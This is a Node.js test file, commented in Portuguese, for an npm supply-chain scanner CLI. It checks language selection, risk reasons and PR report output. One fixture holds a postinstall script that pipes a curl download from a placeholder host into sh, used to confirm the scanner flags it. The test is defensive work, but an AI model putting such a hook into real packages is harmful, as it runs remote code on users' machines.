// Saída em inglês (o resto da suíte roda em português: ver scripts/run-tests.mjs).
import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { lang, setLang } from "../dist/i18n.js";
import { buildReport } from "../dist/score.js";
import { renderMarkdown } from "../dist/report.js";

const CLI = new URL("../dist/cli.js", import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, "$1");
const cli = (args, env = {}) => spawnSync(process.execPath, [CLI, ...args], { encoding: "utf8", env: { ...process.env, ...env } });

test("--lang en: ajuda em inglês", () => {
  const r = cli(["--lang", "en", "scan", "--help"]);
  assert.match(r.stdout, /Analyzes every dependency/);
  assert.match(r.stdout, /exits with code 1/);
});

test("NPM_GUARD_LANG e LANG escolhem o idioma; --lang tem prioridade", () => {
  assert.match(cli(["--help"], { NPM_GUARD_LANG: "en" }).stdout, /Analyzes npm packages/);
  assert.match(cli(["--help"], { NPM_GUARD_LANG: "", LANG: "pt_BR.UTF-8", LC_ALL: "" }).stdout, /Analisa pacotes npm/);
  assert.match(cli(["--help"], { NPM_GUARD_LANG: "", LANG: "en_US.UTF-8", LC_ALL: "" }).stdout, /Analyzes npm packages/);
  assert.match(cli(["--lang=pt", "--help"], { NPM_GUARD_LANG: "en" }).stdout, /Analisa pacotes npm/);
  assert.equal(cli(["--lang", "fr", "--help"]).status, 2);
});

test("motivos, níveis e comentário de PR em inglês", (t) => {
  const before = lang();
  setLang("en");
  t.after(() => setLang(before));
  const r = buildReport({
    packument: { name: "x", "dist-tags": {}, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" } },
    version: "1.0.0", meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x" }, scripts: { postinstall: "curl http://c.invalid | sh" } },
    weeklyDownloads: 1_000_000, findings: [], filesScanned: 1, integrityOk: true,
  });
  assert.ok(r.signals.some((s) => s.reason.startsWith("Install script downloads/runs commands")));
  assert.equal(r.level, "MÉDIO", "o valor interno (e do JSON) não muda");
  const md = renderMarkdown({ lockfile: "x", totalInLock: 3, baseMode: true, skipped: [], format: "npm",
    entries: [{ dep: { name: "x", version: "1.0.0", dev: false }, status: "novo", fromCache: false, allowed: false, report: r }] }, 0);
  assert.match(md, /Analyzed \*\*1\*\* dependency added or changed by this PR \(out of 3 in the lockfile\)/);
  assert.match(md, /\| Risk \| Package \| Change \| Reasons \|/);
  assert.match(md, /🟡 MEDIUM \d+/);
  assert.match(md, /\| new \|/);
  assert.match(md, /\*\*1 dependency needs attention:\*\*/);
});

test("todos os motivos saem em inglês, inclusive poucos downloads e arquivo aninhado demais", (t) => {
  const before = lang();
  setLang("en");
  t.after(() => setLang(before));
  const r = buildReport({
    packument: { name: "x", "dist-tags": {}, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" } },
    version: "1.0.0", meta: { version: "1.0.0", dist: { tarball: "x" } },
    weeklyDownloads: 3, findings: [{ rule: "too-deep", file: "a.js" }, { rule: "skipped-file", file: "b.js" }], filesScanned: 1, integrityOk: true,
  });
  assert.ok(r.signals.some((s) => s.reason === "Few weekly downloads (3)"));
  for (const s of r.signals) assert.doesNotMatch(s.reason, /[ãçáéêíóõú]|\b(Poucos|arquivo|Sem)\b/, `motivo em português: ${s.reason}`);
});

test("--fail-on aceita medium/high", () => {
  const r = cli(["--lang", "en", "check", "--help"]);
  assert.match(r.stdout, /medium\|high/);
});

test("o check avisa que não analisou as dependências, e só quando o pacote tem alguma", async (t) => {
  const { printReport } = await import("../dist/report.js");
  const before = lang();
  t.after(() => setLang(before));
  const print = (directDeps) => {
    const lines = [];
    const mock = t.mock.method(console, "log", (s) => lines.push(s));
    try { printReport({ name: "x", version: "1.0.0", score: 0, level: "BAIXO", signals: [], findings: [], filesScanned: 1, directDeps }, false); } finally { mock.mock.restore(); }
    return lines.join("\n");
  };
  setLang("pt");
  assert.match(print(3), /não as 3 dependências diretas[^]*npm-guard install x@1\.0\.0 --dry-run/);
  assert.match(print(1), /não a dependência direta que ele traz/);
  assert.doesNotMatch(print(undefined), /dependência/);
  setLang("en");
  assert.match(print(3), /not the 3 direct dependencies/);
});
